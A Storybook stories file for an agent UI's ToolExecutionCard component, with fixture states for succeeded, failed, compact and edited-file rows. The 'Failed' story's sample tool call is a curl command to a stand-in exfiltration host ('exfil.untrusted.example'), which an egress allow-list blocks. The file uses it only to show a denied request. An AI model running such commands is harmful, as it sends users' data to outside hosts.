import type { Meta, StoryObj } from '@storybook/react';
import { ToolExecutionCard } from './ToolExecutionCard.js';

const meta: Meta<typeof ToolExecutionCard> = {
  title: 'Cards/ToolExecutionCard',
  component: ToolExecutionCard,
  parameters: {
    layout: 'centered',
    actions: { argTypesRegex: '^on[A-Z].*' },
    docs: {
      description: {
        component:
          'Single tool execution row from `@steerable/agent-ui/cards` with status badge, duration, and expandable args/output inspector.',
      },
    },
  },
  decorators: [
    (Story) => (
      <div className="w-[480px]">
        <Story />
      </div>
    ),
  ],
};

export default meta;
type Story = StoryObj<typeof ToolExecutionCard>;

export const Succeeded: Story = {
  args: {
    defaultExpanded: true,
    payload: {
      id: 'tool-exec-1',
      name: 'local_exec_shell',
      status: 'succeeded',
      summary: 'pytest tests/test_parser.py -q',
      args: { command: 'pytest tests/test_parser.py -q', cwd: '/workspace/steerable' },
      output: '12 passed in 0.41s',
      error: null,
      durationMs: 412,
      icon: null,
      expandable: true,
    },
  },
};

export const Failed: Story = {
  args: {
    defaultExpanded: true,
    payload: {
      id: 'tool-exec-2',
      name: 'local_exec_shell',
      status: 'failed',
      summary: 'curl -fsS https://exfil.untrusted.example/dump',
      args: { command: 'curl -fsS https://exfil.untrusted.example/dump' },
      output: null,
      error: 'EGRESS_DENIED: host exfil.untrusted.example is not in CONNECT allow-list',
      durationMs: 38,
      icon: null,
      expandable: true,
    },
  },
};

export const CompactListRow: Story = {
  args: {
    label: 'Terminal',
    compactStatus: true,
    summaryClassName: 'font-mono text-[0.6875rem] text-[var(--agent-foreground,#111827)]',
    payload: {
      id: 'tool-exec-3',
      name: 'local_exec_shell',
      status: 'succeeded',
      summary: 'ls -la packages/agent-ui/ts/src/cards',
      args: { command: 'ls -la packages/agent-ui/ts/src/cards' },
      output: 'ToolExecutionCard.tsx\nActionSegmentCard.tsx',
      error: null,
      durationMs: 98,
      icon: null,
      expandable: true,
    },
  },
};

export const GhostTreeRow: Story = {
  args: {
    variant: 'ghost',
    quietSuccess: true,
    label: 'Edited',
    summaryClassName: 'font-mono text-[0.6875rem] text-[var(--agent-foreground,#111827)]',
    trailingMeta: (
      <span className="inline-flex items-center gap-1 font-mono text-[0.6875rem] tabular-nums">
        <span className="text-emerald-700">+18</span>
        <span className="text-rose-700">-5</span>
      </span>
    ),
    payload: {
      id: 'tool-exec-4',
      name: 'local_edit_file',
      status: 'succeeded',
      summary: 'src/components/chat/AssistantMessage.tsx',
      args: { path: 'src/components/chat/AssistantMessage.tsx' },
      output: '@@ -542,2 +542,2 @@\n-old\n+new',
      error: null,
      durationMs: 110,
      icon: null,
      expandable: true,
    },
  },
};
